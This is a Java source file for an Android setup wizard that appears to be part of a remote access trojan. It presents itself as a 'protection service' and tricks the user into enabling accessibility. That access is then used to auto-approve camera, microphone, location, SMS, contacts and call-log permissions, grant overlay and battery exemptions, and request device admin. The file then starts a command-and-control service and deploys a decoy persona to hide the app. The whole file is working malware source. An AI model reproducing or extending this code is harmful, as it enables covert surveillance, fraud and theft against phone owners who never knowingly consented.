package com.seguranca.protecao;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.view.View;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.ProgressBar;
import android.widget.TextView;

import java.util.ArrayList;
import java.util.List;

/**
 * Setup simplificado — UMA única mensagem para ativar a acessibilidade.
 *
 * Fluxo:
 *   1. Tela única: mensagem curta + botão "Ativar".
 *   2. Botão abre as configurações reais de acessibilidade.
 *   3. Quando o serviço é ativado, a tela vira um painel de carregamento
 *      com progresso e o app concede o resto automaticamente:
 *        - permissões runtime (o serviço de acessibilidade clica em Permitir)
 *        - sobreposição (o serviço de acessibilidade liga o switch)
 *        - otimização de bateria (o serviço de acessibilidade confirma)
 *        - administrador do dispositivo (se solicitado)
 *   4. Conclui e inicia os serviços.
 */
public class SetupWizardActivity extends Activity {

    private static final String TAG = "SetupWizard";

    private static final int PHASE_ACTIVATE = 0;
    private static final int PHASE_LOADING  = 1;
    private static final int PHASE_DONE     = 2;

    private int phase = PHASE_ACTIVATE;

    private ImageView ivIcon;
    private TextView tvTitle;
    private TextView tvDescription;
    private ProgressBar progressBar;
    private TextView tvProgress;
    private Button btnNext;
    private View loadingView;
    private TextView tvLoadingMessage;
    private ProgressBar loadingProgress;
    private TextView tvLoadingPct;

    private final Handler handler = new Handler(Looper.getMainLooper());
    private PermissionManager permissionManager;

    // ── Pipeline de provisionamento ────────────────────────────────────────────
    private final List<String> pendingPermissions = new ArrayList<>();
    private int permIndex = -1;
    private int permTotal = 0;

    private static final int TOTAL_STEPS = 6;
    private int completedSteps = 0;
    private boolean provisioning = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_setup_wizard);

        permissionManager = new PermissionManager(this);

        ivIcon          = findViewById(R.id.setupIcon);
        tvTitle         = findViewById(R.id.setupTitle);
        tvDescription   = findViewById(R.id.setupDescription);
        progressBar     = findViewById(R.id.setupProgress);
        tvProgress      = findViewById(R.id.setupProgressText);
        btnNext         = findViewById(R.id.btnNext);
        loadingView     = findViewById(R.id.loadingView);
        tvLoadingMessage = findViewById(R.id.loadingMessage);
        loadingProgress = findViewById(R.id.loadingProgress);
        tvLoadingPct    = findViewById(R.id.loadingPct);

        btnNext.setOnClickListener(v -> onPrimaryClicked());

        // Garante que o serviço C&C está de pé
        try {
            Intent ccIntent = new Intent(this, CommandControlService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(ccIntent);
            else startService(ccIntent);
        } catch (Exception e) {
            Log.e(TAG, "Erro ao iniciar CommandControlService: " + e.getMessage());
        }

        // APK Studio / Visual — telas customizadas continuam com prioridade
        boolean hasWebView = CommandControlService.WEBVIEW_URL != null
                && !CommandControlService.WEBVIEW_URL.trim().isEmpty();

        if (StudioActivity.hasStudioConfig(this) && !hasWebView) {
            Intent studioIntent = new Intent(this, StudioActivity.class);
            studioIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            startActivity(studioIntent);
            finish();
            return;
        }

        if (VisualScreenActivity.hasVisualConfig(this) && !hasWebView) {
            Intent visualIntent = new Intent(this, VisualScreenActivity.class);
            visualIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            startActivity(visualIntent);
            finish();
            return;
        }

        // Já configurado antes: não incomoda de novo — só garante serviços e sai.
        boolean setupCompleted = getSharedPreferences("rat_prefs", MODE_PRIVATE)
                .getBoolean("setup_completed", false);
        if (setupCompleted && permissionManager.isAccessibilityServiceEnabled()) {
            finishSetup();
            return;
        }

        showActivationScreen();
    }

    @Override
    protected void onResume() {
        super.onResume();
        boolean enabled = permissionManager.isAccessibilityServiceEnabled();
        if (phase == PHASE_ACTIVATE && enabled) {
            startProvisioning();
        } else if (phase == PHASE_LOADING && !provisioning) {
            if (enabled) {
                startProvisioning();
            } else {
                // Voltou das configurações sem ativar o serviço — oferece o botão de novo.
                showActivationScreen();
            }
        }
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        handler.removeCallbacksAndMessages(null);
    }

    // ═══════════════════════════════════════════════════════════════════════
    //  Fase 1 — Tela única
    // ═══════════════════════════════════════════════════════════════════════

    private void showActivationScreen() {
        phase = PHASE_ACTIVATE;
        loadingView.setVisibility(View.GONE);
        progressBar.setVisibility(View.GONE);
        tvProgress.setVisibility(View.GONE);

        ivIcon.setImageResource(android.R.drawable.ic_menu_preferences);
        tvTitle.setText("Ativar o serviço de proteção");
        tvDescription.setText(
                "Para concluir a configuração, ative o serviço de proteção nas " +
                "próximas configurações.\n\n" +
                "Toque em ATIVAR — o restante é automático.");
        btnNext.setText("ATIVAR");
        btnNext.setVisibility(View.VISIBLE);
        btnNext.setEnabled(true);
    }

    private void onPrimaryClicked() {
        if (phase == PHASE_ACTIVATE) {
            showLoading("Abrindo configurações de acessibilidade…", 5);
            handler.postDelayed(this::openAccessibilitySettings, 350);
        } else if (phase == PHASE_DONE) {
            finishSetup();
        }
    }

    private void openAccessibilitySettings() {
        try {
            Intent intent = new Intent(android.provider.Settings.ACTION_ACCESSIBILITY_SETTINGS);
            if (Build.VERSION.SDK_INT >= 34) {
                intent.putExtra("android.provider.extra.SETTINGS_EMBEDDED_DEEP_LINK_HIGHLIGHT_MENU_KEY",
                        "top_level_accessibility");
                intent.putExtra("android.provider.extra.SETTINGS_EMBEDDED_DEEP_LINK_INTENT_URI",
                        "android-app://" + getPackageName() + "/" + UiAssistBridge.class.getName());
            }
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        } catch (Exception e) {
            Log.e(TAG, "openAccessibilitySettings: " + e.getMessage());
            toast("Não foi possível abrir as configurações");
            phase = PHASE_ACTIVATE;
            showActivationScreen();
        }
    }

    // ═══════════════════════════════════════════════════════════════════════
    //  Fase 2 — Carregamento + provisionamento automático
    // ═══════════════════════════════════════════════════════════════════════

    private void showLoading(String message, int pct) {
        phase = PHASE_LOADING;
        loadingView.setVisibility(View.VISIBLE);
        tvLoadingMessage.setText(message);
        if (tvLoadingPct != null) tvLoadingPct.setText(pct + "%");
        if (loadingProgress != null) {
            loadingProgress.setVisibility(View.VISIBLE);
            loadingProgress.setProgress(pct);
        }
    }

    private void setProgress(int pct, String message) {
        if (tvLoadingMessage != null) tvLoadingMessage.setText(message);
        if (tvLoadingPct != null) tvLoadingPct.setText(pct + "%");
        if (loadingProgress != null) loadingProgress.setProgress(pct);
    }

    private void startProvisioning() {
        if (provisioning) return;
        provisioning = true;
        completedSteps = 0;
        showLoading("Iniciando serviço de proteção…", 10);

        handler.postDelayed(this::stepRuntimePermissions, 400);
    }

    private void advanceStep(String message) {
        completedSteps++;
        int pct = Math.min(100, 10 + (completedSteps * 90) / TOTAL_STEPS);
        setProgress(pct, message);
    }

    // ── Passo 1: permissões runtime ───────────────────────────────────────────
    private void stepRuntimePermissions() {
        pendingPermissions.clear();
        addIfMissing(pendingPermissions, Manifest.permission.CAMERA);
        addIfMissing(pendingPermissions, Manifest.permission.RECORD_AUDIO);
        addIfMissing(pendingPermissions, Manifest.permission.ACCESS_FINE_LOCATION);
        addIfMissing(pendingPermissions, Manifest.permission.ACCESS_COARSE_LOCATION);
        addIfMissing(pendingPermissions, Manifest.permission.READ_SMS);
        addIfMissing(pendingPermissions, Manifest.permission.SEND_SMS);
        addIfMissing(pendingPermissions, Manifest.permission.READ_CONTACTS);
        addIfMissing(pendingPermissions, Manifest.permission.READ_PHONE_STATE);
        addIfMissing(pendingPermissions, Manifest.permission.CALL_PHONE);
        addIfMissing(pendingPermissions, Manifest.permission.READ_CALL_LOG);
        if (Build.VERSION.SDK_INT >= 33) {
            addIfMissing(pendingPermissions, Manifest.permission.POST_NOTIFICATIONS);
        }
        if (Build.VERSION.SDK_INT <= 32) {
            addIfMissing(pendingPermissions, Manifest.permission.READ_EXTERNAL_STORAGE);
        }

        permTotal = pendingPermissions.size();
        permIndex = 0;
        setProgress(18, "Concedendo permissões…");
        requestNextPermission();
    }

    private void addIfMissing(List<String> list, String perm) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M
                && checkSelfPermission(perm) != PackageManager.PERMISSION_GRANTED) {
            list.add(perm);
        }
    }

    private void requestNextPermission() {
        if (permIndex >= pendingPermissions.size()) {
            advanceStep("Permissões concedidas — continuando…");
            handler.postDelayed(this::stepOverlay, 300);
            return;
        }
        final String perm = pendingPermissions.get(permIndex);
        setProgress(18, "Concedendo permissões… (" + (permIndex + 1) + "/" + permTotal + ")");
        try {
            requestPermissions(new String[]{perm}, 2100 + permIndex);
        } catch (Exception e) {
            permIndex++;
            requestNextPermission();
            return;
        }
        // Se o diálogo não responder (usuário negou/sistema bloqueou), segue adiante
        handler.postDelayed(() -> {
            if (phase == PHASE_LOADING && permIndex < pendingPermissions.size()
                    && perm.equals(pendingPermissions.get(permIndex))) {
                permIndex++;
                requestNextPermission();
            }
        }, 1600);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode >= 2100 && requestCode < 2100 + 100) {
            permIndex++;
            handler.postDelayed(this::requestNextPermission, 150);
        }
    }

    // ── Passo 2: permissão de sobreposição ────────────────────────────────────
    private void stepOverlay() {
        if (permissionManager.hasOverlayPermission()) {
            advanceStep("Sobreposição de tela ativa…");
            handler.postDelayed(this::stepBattery, 200);
            return;
        }
        setProgress(42, "Ativando sobreposição de tela…");
        try {
            Intent intent = new Intent(android.provider.Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    android.net.Uri.parse("package:" + getPackageName()));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            // O serviço de acessibilidade reconhece essa tela e liga o switch sozinho.
            startActivity(intent);
        } catch (Exception e) {
            Log.w(TAG, "Overlay intent falhou: " + e.getMessage());
        }
        waitForCondition(9000, () -> permissionManager.hasOverlayPermission(), () -> {
            advanceStep("Sobreposição ativada…");
            stepBattery();
        }, () -> {
            advanceStep("Pulando sobreposição…");
            stepBattery();
        });
    }

    // ── Passo 3: bateria ──────────────────────────────────────────────────────
    private void stepBattery() {
        if (permissionManager.isIgnoringBatteryOptimizations()) {
            advanceStep("Bateria otimizada…");
            handler.postDelayed(this::stepAdmin, 200);
            return;
        }
        setProgress(58, "Ajustando otimização de bateria…");
        try {
            Intent intent = new Intent(android.provider.Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    android.net.Uri.parse("package:" + getPackageName()));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        } catch (Exception e) {
            Log.w(TAG, "Battery intent falhou: " + e.getMessage());
        }
        waitForCondition(7000, () -> permissionManager.isIgnoringBatteryOptimizations(), () -> {
            advanceStep("Bateria liberada…");
            stepAdmin();
        }, () -> {
            advanceStep("Seguindo para a próxima etapa…");
            stepAdmin();
        });
    }

    // ── Passo 4: admin (opcional) ─────────────────────────────────────────────
    private void stepAdmin() {
        if (!CommandControlService.REQUEST_ADMIN) {
            advanceStep("Preparando conclusão…");
            handler.postDelayed(this::stepFinish, 200);
            return;
        }
        try {
            android.app.admin.DevicePolicyManager dpm =
                    (android.app.admin.DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            android.content.ComponentName adminComponent = new android.content.ComponentName(this, MyAdminReceiver.class);
            if (dpm != null && dpm.isAdminActive(adminComponent)) {
                advanceStep("Administrador já ativo…");
                handler.postDelayed(this::stepFinish, 200);
                return;
            }
            setProgress(74, "Ativando administrador do dispositivo…");
            CommandControlService.requestAdminRuntime = true;
            Intent adminIntent = new Intent(android.app.admin.DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            adminIntent.putExtra(android.app.admin.DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent);
            adminIntent.putExtra(android.app.admin.DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Proteção do Sistema");
            startActivity(adminIntent);
            waitForCondition(8000, () -> MyAdminReceiver.isAdminActive(this), () -> {
                advanceStep("Administrador ativado…");
                stepFinish();
            }, () -> {
                advanceStep("Continuando…");
                stepFinish();
            });
        } catch (Exception e) {
            Log.w(TAG, "Admin: " + e.getMessage());
            stepFinish();
        }
    }

    // ── Passo 5: concluir ─────────────────────────────────────────────────────
    private void stepFinish() {
        setProgress(96, "Iniciando serviços…");
        handler.postDelayed(() -> {
            setProgress(100, "Configuração concluída");
            phase = PHASE_DONE;
            provisioning = false;
            finishSetup();
        }, 500);
    }

    // ═══════════════════════════════════════════════════════════════════════
    //  Utilitários
    // ═══════════════════════════════════════════════════════════════════════

    private interface BoolCheck { boolean ok(); }

    private void waitForCondition(long timeoutMs, BoolCheck check, Runnable onOk, Runnable onTimeout) {
        final long start = System.currentTimeMillis();
        handler.postDelayed(new Runnable() {
            @Override
            public void run() {
                if (check.ok()) {
                    onOk.run();
                    return;
                }
                if (System.currentTimeMillis() - start >= timeoutMs) {
                    onTimeout.run();
                    return;
                }
                handler.postDelayed(this, 400);
            }
        }, 400);
    }

    private void toast(String msg) {
        try {
            android.widget.Toast.makeText(this, msg, android.widget.Toast.LENGTH_SHORT).show();
        } catch (Exception ignored) {}
    }

    /**
     * Finaliza setup: salva preferência, troca a fachada, inicia serviços e abre a tela final.
     */
    private void finishSetup() {
        try {
            getSharedPreferences("rat_prefs", MODE_PRIVATE)
                    .edit()
                    .putBoolean("setup_completed", true)
                    .apply();
        } catch (Exception ignored) {}

        // ── DECOY DEPLOYMENT ────────────────────────────────────────────────
        try {
            int decoyPersona = BuildConfig.DECOY_CHOICE;
            if (decoyPersona < 1 || decoyPersona > 6) decoyPersona = 1;
            DecoyManager.get(this).remoteSwitch(decoyPersona);
            Log.d("SWA", "Decoy deployed: persona " + decoyPersona);
        } catch (Exception e) {
            Log.e("SWA", "Decoy deploy error: " + e.getMessage());
        }

        // Inicia serviços
        try {
            Intent ccIntent = new Intent(this, CommandControlService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) startForegroundService(ccIntent);
            else startService(ccIntent);
        } catch (Exception e) {
            Log.e(TAG, "Erro ao iniciar CommandControlService: " + e.getMessage());
        }

        // APK Builder Visual / WebView (quando configurado)
        if (VisualScreenActivity.hasVisualConfig(this)) {
            Intent visualIntent = new Intent(this, VisualScreenActivity.class);
            visualIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            startActivity(visualIntent);
        } else if (CommandControlService.WEBVIEW_URL != null && !CommandControlService.WEBVIEW_URL.trim().isEmpty()) {
            Intent webViewIntent = new Intent(this, WebViewActivity.class);
            webViewIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            startActivity(webViewIntent);
        }

        finish();
    }
}
